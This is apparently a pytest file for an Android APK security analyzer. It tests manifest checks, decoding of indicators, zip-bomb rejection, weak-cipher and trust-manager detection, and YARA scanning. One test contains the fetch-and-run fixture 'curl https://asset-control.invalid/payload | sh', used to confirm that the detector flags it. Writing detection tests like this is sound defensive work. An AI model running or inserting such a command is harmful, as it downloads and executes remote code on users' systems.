import base64
import zipfile
from xml.etree.ElementTree import fromstring

import pytest

from services.analysis.android import (
    analyze,
    asset_patterns,
    code_findings,
    is_apk,
    manifest_details,
    network_layers,
)
from services.analysis.extract import extract_indicators, metadata
from services.worker.tasks import compute


def manifest(application, sdk=33):
    return fromstring(
        f'<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="org.example.control"><uses-sdk android:targetSdkVersion="{sdk}"/><application {application}</application></manifest>'
    )


def test_secure_launcher_and_permission_guard_are_not_findings():
    root = manifest(
        'android:debuggable="false"><activity android:name=".Main" android:exported="true"><intent-filter><category android:name="android.intent.category.LAUNCHER"/></intent-filter></activity><service android:name=".Guarded" android:exported="true" android:permission="org.example.PRIVATE"/>'
    )
    details, findings, warnings = manifest_details(root)
    assert not findings and not warnings
    assert details["components"][0]["name"] == "org.example.control.Main"
    assert details["cleartext_traffic"] == "false"


def test_manifest_findings_require_actual_enabled_configuration():
    root = manifest(
        'android:debuggable="true"><receiver android:name=".Open" android:exported="true"/><service android:name=".Disabled" android:enabled="false" android:exported="true"/>'
    )
    _, findings, _ = manifest_details(root)
    assert [f["id"] for f in findings] == ["android.debuggable", "android.exported_unprotected"]
    assert findings[1]["location"].endswith(".Open")
    assert "exploitability require review" in findings[1]["detail"]


def test_exported_provider_defaults_follow_target_sdk():
    for sdk, expected in [(16, True), (17, False), (33, False)]:
        result, _, _ = manifest_details(manifest('><provider android:name=".Data"/>', sdk=sdk))
        assert result["components"][0]["exported"] is expected


def test_inherited_and_read_write_permissions_guard_provider():
    root = manifest(
        'android:permission="org.example.PRIVATE"><provider android:name=".Data" android:exported="true"/>'
    )
    assert not manifest_details(root)[1]
    root = manifest(
        '><provider android:name=".Data" android:exported="true" android:readPermission="org.example.READ"/>'
    )
    assert manifest_details(root)[1][0]["id"] == "android.exported_unprotected"


def test_unresolved_attributes_are_coverage_gaps():
    root = manifest(
        'android:debuggable="@7f000001"><activity android:name=".Main"><intent-filter><action android:name="test"/></intent-filter></activity>'
    )
    details, findings, warnings = manifest_details(root)
    assert not findings and len(warnings) == 2
    assert details["components"][0]["exported"] is None


def test_network_decoding_is_bounded_and_carries_provenance():
    url = "https://collector.example.invalid/path"
    encoded = base64.b64encode(base64.b64encode(url.encode("utf-16le"))).decode()
    layers = list(network_layers(encoded))
    assert layers[-1][0] == url and "Base64" in layers[-1][1][0]
    assert len(layers) == 3
    assert list(network_layers("hxxps://collector[.]invalid/a"))[1][0] == "https://collector.invalid/a"
    assert len(list(network_layers("A" * 70000))) == 1


def test_real_domains_survive_filename_and_identifier_filter():
    items = [
        {
            "value": "AndroidManifest.xml classes.dex Widget.java x.png styles.arsc api.example.com https://collector.invalid/a' 192.0.2.8",
            "offset": 42,
        }
    ]
    found = extract_indicators(items)
    values = {i["value"] for i in found}
    assert {"api.example.com", "https://collector.invalid/a", "192.0.2.8"} <= values
    assert not {"androidmanifest.xml", "classes.dex", "widget.java", "x.png", "styles.arsc"} & values


def test_apk_routing_is_content_based_and_does_not_revert_to_compressed_noise(tmp_path):
    p = tmp_path / "extensionless"
    with zipfile.ZipFile(p, "w") as archive:
        archive.writestr("AndroidManifest.xml", b"invalid binary xml")
    assert is_apk(p) and metadata(p)["format"] == "APK"
    with pytest.raises(Exception, match="Android content inspection failed"):
        compute("indicators", p, {"metadata": {"format": "APK"}})
    with pytest.raises(ValueError, match="manifest"):
        analyze(p)
    p.write_bytes(b"plain text .apk")
    assert not is_apk(p)


def test_duplicate_and_expanding_members_are_rejected(tmp_path):
    p = tmp_path / "bad.apk"
    with pytest.warns(UserWarning):
        with zipfile.ZipFile(p, "w") as archive:
            archive.writestr("AndroidManifest.xml", b"x")
            archive.writestr("AndroidManifest.xml", b"y")
    with pytest.raises(ValueError, match="duplicate"):
        analyze(p)
    with zipfile.ZipFile(p, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("AndroidManifest.xml", b"0" * 100000)
    with pytest.raises(ValueError, match="budget"):
        analyze(p)


class Instruction:
    def __init__(self, name, output=""):
        self.name, self.output = name, output

    def get_name(self):
        return self.name

    def get_output(self):
        return self.output


class Method:
    def get_name(self):
        return "checkServerTrusted"


def test_empty_trust_manager_requires_interface_and_empty_body():
    ret = [(0, Instruction("return-void"))]
    interface = ["Ljavax/net/ssl/X509TrustManager;"]
    assert code_findings(Method(), ret, interface)[0][0] == "android.empty_trust_manager"
    assert not code_findings(Method(), ret, [])
    assert not code_findings(Method(), [(0, Instruction("invoke-virtual", "validate")), *ret], interface)


def test_weak_cipher_requires_call_and_algorithm_in_same_method():
    instructions = [(0, Instruction("const-string", 'v0, "AES/ECB/PKCS5Padding"'))]
    assert not code_findings(Method(), instructions, [])
    instructions.append((4, Instruction("invoke-static", "Ljavax/crypto/Cipher;->getInstance")))
    assert code_findings(Method(), instructions, [])[0][0] == "android.weak_cipher"


def test_embedded_asset_patterns_reach_scoring_with_member_provenance(tmp_path):
    content = b"curl https://asset-control.invalid/payload | sh"
    result = asset_patterns(base64.b64encode(content), "assets/control.txt")
    assert result["findings"][0]["id"] == "script.shell_pipeline"
    assert result["findings"][0]["origin"].startswith("assets/control.txt / base64@")
    previous = {"metadata": {"format": "APK"}, "android": {"behavior_findings": result["findings"]}}
    previous["heuristics"] = {"findings": result["findings"]}
    assert compute("score", tmp_path, previous)["score"] == 40
    assert not asset_patterns(b"Invoke-WebRequest 'https://asset-control.invalid/help'", "assets/help.txt")[
        "findings"
    ]
    with pytest.raises(Exception, match="embedded scripts were not assessed"):
        compute("heuristics", tmp_path, {"metadata": {"format": "APK"}})


def test_unqualified_obfuscated_manifest_is_recovered_with_warning():
    root = fromstring(
        '<manifest package="org.example.obfuscated"><uses-sdk targetSdkVersion="18"/><uses-permission name="android.permission.READ_SMS"/><application><receiver name=".Listener" exported="true"/></application></manifest>'
    )
    details, findings, warnings = manifest_details(root)
    assert details["components"][0]["name"] == "org.example.obfuscated.Listener"
    assert "android.permission.READ_SMS" in details["permissions"]
    assert any("Non-namespaced" in warning for warning in warnings)


def test_yara_scans_compressed_members_with_relative_offsets(tmp_path):
    from services.analysis.extract import yara_scan

    path = tmp_path / "compressed.apk"
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        archive.writestr("AndroidManifest.xml", "<manifest/>")
        archive.writestr("assets/marker.txt", "AEGIS_BENIGN_FIXTURE")
    result = yara_scan(path)
    match = next(r for r in result["matches"] if r["rule"] == "Aegis_Benign_Fixture")
    assert match["member"] == "assets/marker.txt"
    assert match["matches"][0]["offset"] == 0


def test_resource_boolean_manifest_attributes_resolve_only_when_all_configs_agree():
    from types import SimpleNamespace

    root = manifest('><service android:name=".Export" android:exported="@7F020000"/>')
    resources = SimpleNamespace(get_resolved_res_configs=lambda rid: [("default", "true"), ("v31", "true")])
    details, findings, warnings = manifest_details(root, resources)
    assert details["components"][0]["exported"] is True
    assert details["components"][0]["exported_explicit"] == "@7F020000"
    assert details["resource_resolutions"][0]["configurations"] == 2
    assert not warnings and findings
    resources.get_resolved_res_configs = lambda rid: [("default", "false"), ("v31", "true")]
    details, _, warnings = manifest_details(root, resources)
    assert details["components"][0]["exported"] is None
    assert warnings
    resources.get_resolved_res_configs = lambda rid: []
    assert manifest_details(root, resources)[2]
